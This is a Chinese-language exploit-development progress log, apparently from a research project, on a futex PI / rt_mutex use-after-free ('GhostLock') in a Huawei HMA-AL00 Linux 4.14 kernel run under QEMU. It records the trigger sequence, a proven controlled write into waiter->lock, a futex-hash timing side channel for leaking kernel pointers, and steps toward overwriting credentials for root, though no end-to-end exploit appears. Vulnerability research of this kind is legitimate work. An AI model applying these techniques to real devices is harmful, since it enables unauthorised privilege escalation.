# 离线阶段进展（阶段门与实测结论）

> 本文取代 `PLAN-OFFLINE.md` 里“待执行”的部分，记录**已经跑通并被日志证明**的东西。
> 所有结论都附日志路径，可复现。

---

## 一句话

**原厂内核已经在 QEMU 里跑到用户态**（不再是“只编译、没启动过”）。
这是本轮最大的状态变化：`notes/REPORT.md` §9 里那句“未完成，需真机”
对**启动链路**已经不成立。

`exploit` 侧：futex PI 原语与栈几何探测框架**已在运行中的内核上跑过**，
但**没有完成提权**。距离真机可用仍有一段真实的距离，见 §4。

---

## 1. 已跑通：原厂内核 → 用户态

```
$ TIMEOUT=250 bash scripts/boot-offline.sh
...
===== HMA-AL00 vendor kernel under QEMU =====
Linux version 4.14.116 ... #13 SMP PREEMPT
processor : 0 ... 7
--- hw_futex_pi_enabled ---
1
--- identity / creds ---
  uid=0 euid=0 gid=0
===== READY - entering exploit harness =====
```

日志：`work/baseline/qemu-boot-ok.log`

**这一步顺带验证了三件对 exploit 有直接价值的事**：

| 项 | 结果 | 意义 |
|---|---|---|
| `hw_futex_pi_enabled` | **1** | `notes/REPORT.md` §5 的推导（恒为 1 → `FULL_CHAINWALK`）**实测成立**，不再是纸面推理 |
| 8 个 CPU 在线 | ✅ | 与设备 `nr_cpu_ids=8` 一致，绑核代码可以照跑 |
| `/proc/config.gz` 可读 | ✅ | 与设备一致（设备上也是世界可读） |

启动需要的 cmdline：`hhee_enable=false`（HKIP 走软件位图，否则 `hvc #0` 打死）
和 `-cpu cortex-a76`（只有它报 SSBS，厂商 `has_ssbd_mitigation()` 才不撞无保护 `hvc`）。

## 2. 打过的内核补丁（11 处，全部是“硬件不存在”路径）

完整表格见 `work/PATCHES.md`。共同点：**没有一处改布局、改 CONFIG、或碰 exploit 用到的代码路径**。

每次重编后用 `python3 scripts/verify-offsets.py` 回归：

```
110/110 checks passed
RESULT: all critical layouts verified against device values
```

这 110 项包括 `rt_mutex_waiter.prio=0x50`、`task_struct.pid=0x6f0`、
`cred.cap_effective=0x38`、`file_operations` 全 14 个字段、`rt_mutex` 3 个字段，
以及 27 个符号是否还在。

## 3. exploit 侧：已实测的原语

### 3.1 futex PI 参数语义（曾经写错，已实测定死）

`FUTEX_CMP_REQUEUE_PI` 的参数顺序**不是**直觉顺序：

```
futex(uaddr  = 等待者所等的那把 futex（保持 0）,
      op     = FUTEX_CMP_REQUEUE_PI,
      val    = 1,
      timeout= 1,              // 唤醒数
      uaddr2 = 目标 PI futex（owner 持有）,
      val3   = *uaddr 的期望值 = 0)
```

写反成 `futex(req, ..., pi, 0)` 会返回 `-EAGAIN`（errno 11）且**什么都不发生**。
实测日志：`work/logs/selftest1.log`（错） vs `work/logs/selftest2.log`（对，返回 1）。

> 这是本轮唯一一个“参考实现看漏了、靠自己实测纠正”的点。
> 参考端口里 requeue 相关代码不能盲抄。

### 3.2 栈几何探测：不 panic 的写法

`exploit/src/geom.c` 实现了 `notes/REPORT.md` §6.3 说的黑盒自校准，但**换掉了
HLK 那种“填垃圾 prio 看崩不崩”的做法** —— 那样在 `panic_on_oops=1` 上就是
拿设备赌命。

这里的探针**只写一个合法的、我们持有的 rt_mutex 指针**：

- 命中 → fill 区的 prio 等于 waiter 任务的 prio → `rt_mutex_waiter_equal()` 在
  `[3']` 就早退，**根本不会去读 `waiter->lock`**；
- 未命中 → 内核自己填的 waiter 完好无损，走正常路径。

两种情况下都**没有任何攻击者可控的结构被解引用**。实测：

```
[geom] off=0000 -> MISS
...  (0x00 .. 0x98 全部 MISS)
[geom] SUMMARY hits=0 misses=20 aborts=11  (process survived)
panic=0
```

日志：`work/logs/geom12.log`、`work/logs/geom13.log`

**这是设计上的关键成果**：我们有了一个能在真机上反复跑、失败也只失败在用户态的探针。

### 3.2b GhostLock 触发条件已实测复现 ⭐

这是本轮**第二个关键成果**：漏洞的入口条件在 QEMU 里稳定复现。

构造闭环死锁（W 持有 inner 并在 park 上等 target；O 持有 target 又在 inner 上阻塞），
再 requeue W 的 waiter 到 target，`rt_mutex_adjust_prio_chain()` 必须报死锁：

```
[dl] W(207) LOCK_PI(inner)=0 e=0
[dl] O(208) LOCK_PI(target)=0 e=0
[dl] state: park=0 target=208 inner=2147483855
[dl] CMP_REQUEUE_PI=-1 e=35 (Resource deadlock avoided)   <-- GhostLock 入口
[dl] survived
```

连跑 3 次，3/3 命中 `-EDEADLK`，0 次 panic：`work/logs/deadlock_r{1,2,3}.log`

**意义**：`futex_requeue_pi()` 在 `-EDEADLK` 回滚时会走 `remove_waiter()`，
也就是那个把 `current->pi_blocked_on` 清掉（而不是 `waiter->task->pi_blocked_on`）
的 bug。回滚后 W 的 `pi_blocked_on` 仍然指向**它自己栈上已经失效的 rt_mutex_waiter**。
这就是整条利用链的起点，现在它可复现、可观测、且不 panic。

> 注意：普通的“两个线程 + owner 持有目标锁”**不会**触发 EDEADLK
> （`work/logs/geom14.log` 里 `rq=1` 就是正常 requeue）。
> 必须有真正的环。参考实现里没写清这点，是靠实测确定的。

### 3.3 探测的隔离与观测

- 每次探针跑在 fork 出来的子进程里，父进程 900ms 超时后 `SIGKILL`；
  被 `-EDEADLK` 回滚卡住的等待者只卡住那个子进程。
- 判定用**写回观测**：`do_sys_poll()` 退出时会把 copy 区 `__put_user` 回用户缓冲区，
  所以 poll 返回后看 `fds[off+0x50]` 是不是还是我们放的哨兵值 120，
  就能知道内核有没有覆盖过那块内存。不是靠猜。

### 3.2c GhostLock 触发链：走到崩溃（**此节已被 3.2m 取代**）

> ⚠️ 本节记录的是第 12 轮时的状态（当时写原语未证实）。
> **第 21 轮已证实写原语，见 §3.2m。** 保留本节作为过程记录。

已确定的部分：从 UAF 到内核在 `rt_mutex_adjust_prio_chain` 里崩溃，链路是通的。
**未确定的部分**：崩在 `ffffff9d` 而不是我们盖的值，所以"写原语可用"**不成立**。
下面如实记录已证实的与已推翻的。

链条（每一步都实测）：

```
1. T: LOCK_PI(inner)                          T 持有 inner
2. O: LOCK_PI(target) → LOCK_PI(inner)        O 阻塞在 T 上，成环
3. T: WAIT_REQUEUE_PI(park, target, 1s超时)
4. main: CMP_REQUEUE_PI  → -EDEADLK(35)
       remove_waiter() 清错对象，T->pi_blocked_on 悬空指向 T 自己栈上的 rt_waiter
5. T 的 futex 超时返回 → errno=110
       ⚠️ 信号唤不醒（SIGUSR1 试过，无效）；**超时可以**
6. T 在同一栈上 setsockopt(MCAST_MSFILTER, 0x108)
       → 正好盖住那个已死的 rt_waiter
7. main: sched_setattr(T, nice) → rt_mutex_adjust_pi(T)
       → rt_mutex_adjust_prio_chain 读 T->pi_blocked_on → 进入我们盖的数据
```

**已知的崩溃**（还没证明是"我们的值"造成的）：

```
PC is at _raw_spin_trylock+0x1c/0x50
LR is at rt_mutex_adjust_prio_chain+0x88/0x5a0
Unable to handle kernel paging request at virtual address ffffff9d
```

`LR=+0x88` 对应源码里的 `lock = waiter->lock; ... raw_spin_trylock(&lock->wait_lock)`，
反汇编是 `ldr x28, [x27, #56]`（waiter+0x38 = `lock`），**链路是可疑地正确**。

但**这个结论我收回**，理由是以下实测反证：

| 实验 | 结果 |
|---|---|
| 在 payload 索引 0x28 / 0x58 / 0xc8 各写一次毒值 `0xdead0000dead0000` | **三次崩在同一个地址 `ffffff9d`** |
| `0xffffff9d` 当作有符号 32 位 = **-99 = EADDRNOTAVAIL**（setsockopt 的返回值） | 说明它跟毒值无关 |
| 故障的 `CM=0, WnR=0`（读），而 `[x27+56]` 若 `x27=-99` 正是读 -99 | 与"毒值落地"不符 |

也就是说：**崩溃是真的，但它不是我们盖的值触发的**，而是
`pi_blocked_on` 本身变成了 -99 —— 一个我还没解释清楚的路径。
把这个当成"写原语已验证"是错的，所以不这么写。

> 顺带纠正了参考实现的两处误导：
> - 触发用 `sched_setattr`，**不是**第二次 requeue；
> - 让 waiter 线程回到用户态要用**超时**，信号无效。

### 3.2d 栈帧几何已真正标定，并得出**载体深度约束**

两处错误已修（详见 `notes/CARRIER-GEOMETRY.md`）：

1. `sp+0x160` 被当成 `rt_waiter`，其实是 **`hrtimer_sleeper timeout`**
   （函数带 `abs_time` 时无条件分配）。真正的 waiter 是传给
   `rt_mutex_init_waiter()` 的 `x26 = sp+0x90`。
2. 深度公式重复计了中间帧。

**运行时校验**（`work/logs/control3.log`）：`x27`（`pi_blocked_on`）
= `0xffffffe4356efbf0`，T 的内核栈是 `0xffffffe4356ec000..0xffffffe4356f0000`，
落在偏移 `0x3bf0/0x4000`；扣 `pt_regs`(0x110) 得 E=`0x3ef0`，
与脚本给出的 `rt_waiter = E-0x2e8` 一致。**几何成立。**

（上一轮我写过"waiter 在栈外、模型证伪"——那句是错的，
错在拿了**主线程**的 stack limit 去比**线程 T** 的 waiter，已收回。）

### 3.2e 写原语：已定位为**载体深度不足**，且已量化（**已被 §3.2m 取代**）

> ⚠️ 本节是第 12 轮的过程记录。当时的深度基准 `E-0x2b0` / `E-0x2e8`
> 在第 16 轮实测后被更正为 `0x2d0`（waiter 在 `stack+0x3bf0`，
> 入口 sp 在 `stack+0x3ec0`）。**写原语已在第 21 轮证实，见 §3.2m。**
> 本节的结论"没有任何现成 syscall 能写到"在 `erecovery` 被找到后已不成立。

| 目标 | 深度 | T 栈绝对偏移 |
|---|---|---|
| `rt_waiter.lock` | E-0x2b0 | 0x3c28 |
| `rt_waiter` 基址 | E-0x2e8 | 0x3bf0 |

| 载体 | 写到的绝对偏移 | 够不够 |
|---|---|---|
| `setsockopt(MCAST_MSFILTER)` | 0x3d50..0x3e58 | ❌ 在 waiter **上方** 0x160 |
| `poll` 写回 | 深 0x3c8 起 | ❌ 比 waiter 更深 0x29 |
| `select`/`pselect6` | 0x3d68.. 起 | ❌ |

**没有任何现成 syscall 能把数据写到 E-0x2b0。** 这不是调偏移能解决的：
偏移是编译器定死的栈布局。

已确认写入**确实发生**：把毒值放进 MCAST 后，崩溃值从对照组的 `2`
变成 `-99`（`work/logs/v2_survive.log` vs `work/logs/control3.log`）——
说明载荷落在 waiter **附近并影响了它**，只是没落在 `lock` 字段上。

详细论证与三条出路见 **[WRITE-CARRIER-CONSTRAINT.md](WRITE-CARRIER-CONSTRAINT.md)**。


### 3.2f 第 7 轮：时序修正有效，但盖章仍未被证明

**修正**：之前每次都在 T 的盖章 syscall **返回之后**才触发 walk，那时帧已弹出。
改为让 T **阻塞在 syscall 内部**（`poll(fds,30,-1)` 配无人写入的 pipe），
栈上拷贝的数据在 walk 期间一直有效。信号因此从"不可复现"变为 3/3 一致。

**但对照推翻了它**：把 T 改成阻塞在 `read(pipe,&c,1)`（无大栈数组），
`BUG_ON` 在**同一 PC（`+0x4d8`）、同一 `rtmutex_common.h:69`** 处照样触发。
说明该崩溃是 `-EDEADLK` 之后内核自身状态导致的，**与盖章无关**。

| 实验 | 载体 | 结果 |
|---|---|---|
| 实验组 | `poll(30)` 阻塞 | BUG at +0x4d8 |
| 对照组 | `read(1)` 阻塞 | **BUG at +0x4d8（相同）** |

保留的成果：**"把窗口变成无限长"这个时序骨架是对的**，
以后所有载体实验都应基于它，而不是去抢窗口。

### 3.2g 调试基础设施：`nokaslr` + vmlinux 绝对符号（第 8 轮，已验证）

```
[0] slide = 0  (2MB-aligned: yes)
[0] init_cred  computed=0xffffff800a4030c0 kallsyms=0xffffff800a4030c0 MATCH
```

加 `nokaslr` 后 slide 恒为 0，`build/kout-arm64/vmlinux` 的符号地址**直接可用**，
gdb 能正确解析：

```
Breakpoint 1 at 0xffffff800811e3b0 <rt_mutex_adjust_prio_chain>
```

这为后续**直接观测** `pi_blocked_on` 铺好了路（不再靠崩溃地址反推）。
`work/gdbwatch.py` 已写好完整流程，但当前会话的后台进程会被回收，
需要手动开两个终端跑（命令见 `notes/GDB-OBSERVATION.md`）。


### 3.2h 载体扫描：全内核 675 个 syscall 已扫完，栈路线确认不可用

用 `work/find_carrier.py` 机械扫描 `System.map` 里全部 675 个
`SyS_*`/`sys_*`，计算每个 `copy_from_user` 目的地相对入口 SP 的深度。
目标 `0x300`（gdb 实测 waiter 在栈偏移 `0x3bf0`，`E=0x3ef0`）：

```
scanned 675 syscalls, 0 candidates at depth 0x300 ± 0x30
```

最接近的两个都不行：

| 载体 | 覆盖 | 原因 |
|---|---|---|
| `SyS_poll`（帧 `0x50`） | entries `0x3b38..0x3c28`，**覆盖** | 但 `__NR_poll`(1068) = **ENOSYS**，arm64 原生表不含 `poll` |
| `SyS_ppoll`（帧 `0x90`） | entries `0x3af8..0x3be8` | **差 0x8**，边界全是编译期常量，补不上 |

其余（`quotactl` 0x1a8 / `bpf` 0x178 / `setxattr` 0x158）差更多。

**结论：栈上盖章这条路在本内核上被封死，且原因是结构性的、可证明的。**
详见 [CARRIER-SCAN-COMPLETE.md](CARRIER-SCAN-COMPLETE.md)。


### 3.2i 四层调用链扫描：栈路线彻底穷尽（第 12 轮）

第 11 轮只追一层调用。`work/deep_carrier.py` 追到 **4 层**，累加每层帧大小
后，深度落在 `0x300` 附近的站点**只有 3 个**：

| 站点 | 深度 | 用户可达 | 覆盖 waiter(0x3bf0) |
|---|---|---|---|
| `SyS_poll` | `0x300` | ❌ `__NR_poll`=ENOSYS | ✅ `0x3b38..0x3c28` |
| `SyS_ppoll` | `0x308` | ✅ | ❌ 差 `0x8` |
| `prctl_set_auxv` | `0x2d8` | ❌ 见下 | ❌ 差 `0x28` |

`prctl` 这条路**双重不可达**：
- `PR_SET_MM_MAP`：`# CONFIG_CHECKPOINT_RESTORE is not set`，整段编译掉，实测 `EINVAL`
- `PR_SET_MM_AUXV`：`if (!capable(CAP_SYS_RESOURCE)) return -EPERM;`

`sendmmsg`/`recvmmsg` 的 `0x314/0x324` 只在 32 位兼容路径，拷固定小结构。

**结论：三个候选全部差一点点，且差距都是编译期常量，不可调。**
`poll` 覆盖但不可达；`ppoll` 可达但差 `0x2f8`（第16轮实测更正）；`prctl` 不可达。
详见 [DEEP-SCAN.md](DEEP-SCAN.md)。


### 3.2j 十二轮失败的根本原因已定位（第 13 轮）

**MCAST 在本内核不走栈，走堆。**

`do_ip_setsockopt` 被 LTO 内联/改名为 `do_ip_setsockopt.isra.4`
（`0xffffff8009409e90`，帧 `0x180`）。反汇编：

```
0x940a35c:  bl <memdup_user>       <- MCAST 走这里：堆分配
0x940a850:  bl <memdup_user>
0x940a4e4:  cmp w23, #0x108        (MCAST_MSFILTER 大小)
0x940a228:  add x20, sp, #0x60     <- 唯一的栈拷贝
0x940a22c:  mov x2, #0xc           <- 只有 12 字节（group_req）
0x940a234:  bl <__arch_copy_from_user>
```

参考实现（`refs/.../ghost1.c:920-923`）假设的是**栈缓冲 `sp+0x38`**、
深度 `E-0x248`。**同一个源码，不同内核编译，走完全不同的路径。**

这解释了此前所有令人困惑的现象：
- 盖章后 waiter 里没有标记 → 数据根本没进栈；
- "不盖章对照组"崩溃方式一模一样 → 盖章本来就没发生；
- 换 slot / 换偏移都无效 → 不存在那个栈缓冲。

**教训：载体几何必须按本机 vmlinux 实测，不能照搬参考实现。**

### 已用 gdb 确认的因果链（可靠、可复现）

| 事实 | 验证方式 |
|---|---|
| `pi_blocked_on` 在 task 自己栈上，偏移 `0x3bf0` | gdb 读 `task_struct` |
| 内核解引用 `pi_blocked_on->lock` | 注入 NULL，walk 立刻死 |
| 改 `waiter->prio` 120→139 使 walk 继续 | 断点处写入后 `continue` 再次命中 |


### 3.2k 覆盖判据重扫（第 17 轮）：808 个点，7 个能覆盖，全部不可达

判据修正为 `start_depth >= 0x2d0 且 start_depth - L < 0x2d0`（同时考虑起点与长度）。
`work/coverage_scan.py` 扫了 **808** 个带完整信息的拷贝点：

| 函数 | 自身深度 | 长度 | 允许调用者帧 | 不可达原因 |
|---|---|---|---|---|
| `fts_driver_test_write` | `0x328` | `0x320` | `<0x2c8` | 触摸屏 proc 接口，无设备节点 |
| `thp_mt_wrapper_ioctl_set_coordinate` | `0x340` | `0x19c` | **`<0x12c`** | 实测调用链 `0x180`，超 `0x54` |
| `ts_ioctl_set_coordinates` | `0x51c` | `0x514` | `<0x2c8` | 触摸屏 ioctl，无设备节点 |
| `dpufb_*` ×4 | `0x6f0+` | 长 | `0x420+` | 调用链深度远超预算 |

`/dev` 下 `ts_aft_set_info`、`input_mt_wrapper` 等节点**均不存在**
（驱动已编入内核，但由触摸屏硬件探测注册，QEMU 无此硬件）。

**结论：用正确判据扫完全内核后，栈上盖章确认不可用。**
详见 [COVERAGE-SCAN-RESULT.md](COVERAGE-SCAN-RESULT.md)。


### 3.2l erecovery 载体：深度与可达性都对了，但缺"拷贝后阻塞"（第 19 轮）

补上扫描器最后一个盲区——**变长拷贝**（长度由参数传入），`work/scan_varlen.py`
找到 **160 个**此前被丢弃的站点。其中 `erecovery_write_event_user` 满足前三个条件：

| 条件 | 实测 |
|---|---|
| 深度 | 帧 `0x540`，缓冲区 `sp+0x30`，链 `0xe0` → 覆盖 waiter，偏移 **`0x380`** |
| 内容可控 | `copy_from_user` 1288 字节，全部用户控制 |
| uid 2000 可达 | mknod `/dev/hwlog_exception`（misc 118）+ `ioctl(0xad01)` → **成功** |

**但实测标记没有落到 waiter 上：**

```
waiter+0x38 = 0xffffffc075f96890   (内核原值)
```

原因是 `ioctl` 返回后 `erecovery` 的 `0x540` 帧立即被弹出，随后
`sched_setattr` 让 T 重新入内核并在同深度压入新帧，把整段覆盖。

**对照实验（关键）**：把 `lock` 字段从 `0xdead0000dead0000` 换成良性 `0`，
两者表现完全一致（都无 `rtmutex_common.h:69`）→ **载体确未生效**。

需要的载体必须同时满足：深度 ≈`0x2d0`、用户可控、**拷贝后阻塞**。
`erecovery` 缺最后一条，`ppoll` 缺第一条。详见
[ERECOVERY-CARRIER.md](ERECOVERY-CARRIER.md)。


### 3.2m *** 写原语已证实 ***（第 21 轮）

**21 轮以来第一次拿到可控写原语。** 载体是 `erecovery_write_event_user`，
偏移 `0x380`，T 只发一次系统调用后进入纯用户态自旋。

三次运行，只改 `waiter->lock` 的 8 字节，内核崩溃地址精确跟随：

| 填入的 `lock` | 内核报错地址 | PC |
|---|---|---|
| `0` | `00000000` | `_raw_spin_trylock+0x1c` |
| `0xdead0000dead0000` | `dead0000dead0000` | `_raw_spin_trylock+0x1c` |
| `0xdead0000dead1111` | `dead0000dead1111` | `_raw_spin_trylock+0x1c` |

**内核把 `waiter->lock` 当成 `struct rt_mutex *` 并解引用了它。**

同时确认这是**受控读原语**：指向已映射地址时，崩溃回显 `*(A)`
（`sysctl_bootid` → `00000038`，`init_task` → `00000039`）；
指向 `init_cred` 时 walk 存活并 soft lockup，而非 fault。

详见 [WRITE-PRIMITIVE-PROVEN.md](WRITE-PRIMITIVE-PROVEN.md)。


### 3.2n 「地址已知 ∩ 内容可控」已穷举为空集（第 23 轮）

要让 walk 干净走完，需要 `A` 处 0x40 字节**内容可控**且**地址已知**，落在同一对象。
四类候选全部实测排除：

| 候选 | 地址已知 | 内容可控 | 依据 |
|---|---|---|---|
| 线程内核栈 | ❌ | ✅ | `/proc/<tid>/{stack,syscall,personality}` 均 EPERM；`stat` 的 `kstkesp`=0 |
| `add_key` payload | ❌ | ✅ | `/proc/keys` 只打印序列号 |
| `unix_sock` | ✅ | ❌ | 字段全为标量/内核指针 |
| 静态数据 | ✅ | ❌ | 读 vmlinux `.data`（`0x408610` 字节），满足两级链的 **0 处** |

安全开关：`kptr_restrict=0`（kallsyms 给真实地址）、`perf_event_paranoid=3`、
`dmesg_restrict=1`。`init_thread_union` 是静态符号但只属于 init 栈。

**结论：`地址已知 ∩ 内容可控 = ∅`，不是推测而是穷举。**
详见 [ADDRESS-CONTENT-GAP.md](ADDRESS-CONTENT-GAP.md)。


### 3.2o *** 找到真正的泄露原理：futex 桶计时侧信道 ***（第 24 轮）

前 23 轮一直在找"直接给出地址的文件/接口"，方向错了。参考实现用的是
**计时侧信道**（`KernelSnitch`）。

内核事实（`kernel/futex.c:566`）：私有 futex 的哈希键是
`(current->mm, address, 0)`，而

```c
u32 hash = jhash2((u32 *)key, 3, key->both.offset);
return &futex_queues[hash & (futex_hashsize - 1)];
```

**桶编号直接由 `mm` 指针决定。** 在一个桶里塞满等待者后，对同桶地址做
`FUTEX_WAKE_PRIVATE` 会显著变慢，于是可以用计时反解 `mm`。

本机实测（`exploit/tools/ksnitch.c`，512 等待者、4 核 mask `0x3ff`）：

```
[ks] baseline empty=2128 pile=2140
[ks] loaded  made=512 pile=48056 (22.5x)      <- 信号 22~35 倍，明确
[ks] scan done nslow(>20000ns)=4              <- 4096 页扫出 4~6 个慢点
```

`jhash2` 已按内核源码精确复刻（`JHASH_INITVAL=0xdeadbeef`），
`hashsize = roundup_pow_of_two(256*ncpu)` 也已对齐。

**缺口**：三相确认（唤醒后应变快、重建后应变慢）未补全，因此还未能爆破 `mm`。
详见 [KERNELSNITCH-WORKS.md](KERNELSNITCH-WORKS.md)。

这条路线**不需要任何真机信息**，是本机可以完整做出来的。


### 3.2p 三相确认跑通；`mm` 爆破仍差一步（第 25 轮）

`exploit/tools/ksnitch.c` 已实现完整的 A/B/C 三相侧信道：

```
A: made=512  pile=69168ns (22.5x)   scan -> 7 个慢地址
B: pile 拆掉 -> 同一批地址 2080ns    (快)
C: pile 重建 -> 同一批地址 171208ns  (又慢)
=> 7 个地址全部通过 slow/fast/slow 三相确认
```

**关键对照**：pile 活着时，200 个随机地址里 **0 个**慢（`0/200`），
证明信号是地址特定的，不是"整个 futex 变慢"。

`jhash2` 的四个参数已逐项与内核源码核对（长度 4、词序
`[mm_lo,mm_hi,addr_lo,addr_hi]`、initval `addr%PAGE`、
hashsize `roundup_pow_of_two(256*ncpu)`=1024）。

**未解决**：用上述模型对 7 个已确认地址爆破 `mm`，hashsize 从 256 试到
65536 全部 0 解。待查方向：`alloc_large_system_hash` 对实际 `futex_shift`
的影响，或"慢"的真实原因是相邻桶落在同一 cacheline。

（另记一处自己的错误：第一次爆破用的是**上一次运行**的地址，
跨 boot 的 mmap 地址不同，那次数据本身无效。）


### 3.2q 侧信道哈希模型校准成功（第 26 轮）

用 gdb 在 `hash_futex` 断点处读内核的真实输入/输出：

```
mm = 0xffffffc075ba0e00   address = 0x485000   offset = 0x9ea
返回桶指针 0xffffffc076a39d80 - queues 0xffffffc076a30000 = 0x9d80
struct futex_hash_bucket = 64 字节  ->  index = 0x9d80/0x40 = 630
futex_hashsize 直读 = 0x400 (1024)
```

关键细节（此前一直错在这）：

```c
key->both.offset = address % PAGE_SIZE;
address -= key->both.offset;          /* 地址被页对齐 */
key->private.address = address;       /* 存的是页对齐值 */
```

所以哈希词是 `[mm_lo, mm_hi, page_lo, page_hi]`，`initval = addr % PAGE_SIZE`。

校准结果：

```
jhash2(0x75ba0e00, 0xffffffc0, 0x485000, 0, 0x9ea) & 0x3ff == 630  ✅ 与实测一致
```

三相确认仍稳定通过（`119836 → 2280 → 120188 ns`，6/6），
交替对照也确认信号是地址特定的（pile 慢 10~14 倍，其余地址不变）。

**仍未解决**：用校准后的公式做 `mm` 爆破仍 0 解。原因待定位 —— 需要在
**同一次运行内**同时拿到 pile 地址、被确认的扫描地址和真实 `mm`。
（本轮曾用 gdb 跨运行对比得出"不是桶碰撞"的错误结论，已作废。）

## 4. 没完成的部分（说清楚，不含糊）

| 项 | 状态 | 说明 |
|---|---|---|
| `-EDEADLK` 回滚 + 悬空 `pi_blocked_on` | ✅ 已打通 | 3/3 稳定复现；超时返回后指针仍悬空（信号无效） |
| 内核沿悬空指针走到 `rt_mutex_adjust_prio_chain` | ✅ 已证实 | 崩在 `_raw_spin_trylock`，`LR=+0x88` 正是 `waiter->lock` |
| 栈几何标定 | ✅ 已标定并运行时校验 | `rt_waiter = E-0x2e8`，与 `x27` 实测一致 |
| **盖章写到 `waiter->lock`** | ✅ **已打通（第 21 轮）** | `erecovery` 载体，缓冲区偏移 `0x380`；详见 §3.2m |
| **内核栈地址能拿到（uid 2000）** | ✅ **已打通（第 41 轮）** | SIGSEGV + `print-fatal-signals=1` → 内核打印 `task:`/`task.stack:` 真实地址，只杀那个进程 |
| **`A = stack + 0x3870` 可行** | ✅ **已证实（第 44–45 轮）** | walk 走到断言，`x28==A`、`x24==我们填的值`；**推翻第 43 轮"结构性矛盾"** |
| **pthread 栈跨进程复用** | ✅ 已测（第 45 轮） | 6/11，候选集仅约 23 个对象 |
| **槽位错配 / 分配顺序** | ❌ **当前核心卡点（第 46 轮）** | 泄漏地址与实际栈错配，7/7 未命中；最小干扰命中率 3/10 |
| 页回收 / mm slab / AF_UNIX 3776 | ❌ 未实现 | 需要把某个页变成可控 slab，才能让 fake waiter 指向**可读写的内核内存**而不是栈 |
| `rb_erase_cached` 写原语 | ❌ 未实现 | 有了任意 fake waiter 才能把 `rb_erase` 变成任意写 |
| KASLR slide | ✅ **已解决，且比原计划简单** | uid 2000 下 `/proc/kallsyms` 仍给真实地址（`kptr_restrict=0`），slide 就是 `_text - base`。见 [SLIDE-AND-LEAKS.md](SLIDE-AND-LEAKS.md) |
| `/dev/hisi_perf_ctrl` 无权限检查接口 | ⚠️ 已实测，能力有限 | 节点 0644，uid 2000 可 O_RDONLY；读类回读固定掩码，非任意内存（第 47–48 轮） |
| `pid=0 → cred=init_cred` 提权 | ❌ 未实现 | |
| 端到端 `uid=0` | ❌ 未实现 | |

### 下一步的第一件事（**第 48 轮的当前判断**）

> ⚠️ 下面这段取代第 12 轮的旧计划。**权威状态见
> [CURRENT-STATE.md](CURRENT-STATE.md)**。

**核心卡点：让"泄漏到的栈地址"等于"被 walk 线程的实际栈"。**

栈地址方案每一环都已验证，只差分配顺序命中。候选策略（按可行性）：

1. **同进程内不杀进程地打印自己栈**。`bad_el0_sync` 形状理想
   （无条件 `__show_regs`、只发 SIGILL、可装 handler 不杀进程），
   但 EL0 触发条件难构造（第 41 轮已记录，未解决）。
2. **用 1-bit 探测在 8–11 个候选里搜索**。第 36 轮的 `*(P)==P` 探测可无损
   判定；每次失败会 panic，但真机 `panic_on_oops=1` 本来就是一崩一重启，
   最多 8–11 次 boot 可穷举。判据明确：命中时崩在 `+0x4d8` 且 `x24`==我们填的 `x27`。
3. **缩短泄漏→攻击间隔**，把 3/10 的跨进程命中率继续提高（第 46 轮已证明
   减少干扰有效）。

**为什么没有端到端完成**：核心卡点是分配顺序，不是"再写几十行"能解决的；
且提权还依赖真机条件（`print-fatal-signals`、`exception-trace`、节点模式等）。
参考实现 `refs/ghostlock-hlk-al00/exploit/ghost1.c` 是 **3954 行**，
`refs/ghostlock-414-arm64` 的 rootchain 也是 4000+ 行，且**大量依赖真机时序标定**。
在没有真机的情况下强行写完再声称能用，等于给没验证过的东西贴上"能 root"的标签。

## 5. 真机仍然独占的部分（不会因为离线做得多而消失）

1. **KASLR slide 实际值** —— 可以靠 fake `sched_class` 回读，但首轮要一次真机读数。
2. **真机 clang9+LTO 的栈帧几何** —— 探测程序需要**在真机跑一遍**，这正是 §3.2 那个探针存在的理由。
3. **竞态时序** —— TCG 模拟的时钟不等于真机；KernelSnitch 类的判据必须在真机标定。
4. **HKIP/HHEE 的 EL2 行为** —— QEMU 里走的是软件位图模拟路径，真机走 `hvc`。
5. **`print-fatal-signals` / `exception-trace` 的真机默认值** —— 栈地址泄漏
   依赖这两个开关（第 41 轮）。本环境靠内核 cmdline 打开；真机若默认 0 且不可写，
   栈地址就拿不到。
6. **`/dev/hisi_perf_ctrl` 的真机节点模式与是否存在** —— 本环境节点是 0644、
   需手动 mknod（第 48 轮）；真机若为 0666，写类 handler 可能真可用，价值显著上升。
7. **`/dev/hwlog_exception` 的真机权限与 ioctl 行为** —— 本环境靠 initramfs 预置
   `0666`；真机若仅 root 可开，1288 字节栈载体失效。

## 6. 复现命令

```bash
# 1) 启动到用户态（约 60~90s，TCG）
TIMEOUT=250 bash scripts/boot-offline.sh

# 2) 带 payload 启动
TIMEOUT=250 bash scripts/boot-offline.sh exploit/build/geomtest

# 3) 从 cmdline 给 exploit 传参（免重打 initramfs）
TIMEOUT=250 bash work/qb.sh "0 152 8"

# 4) 每次内核重编后必做：偏移回归
python3 scripts/verify-offsets.py
python3 scripts/gen-target.py
```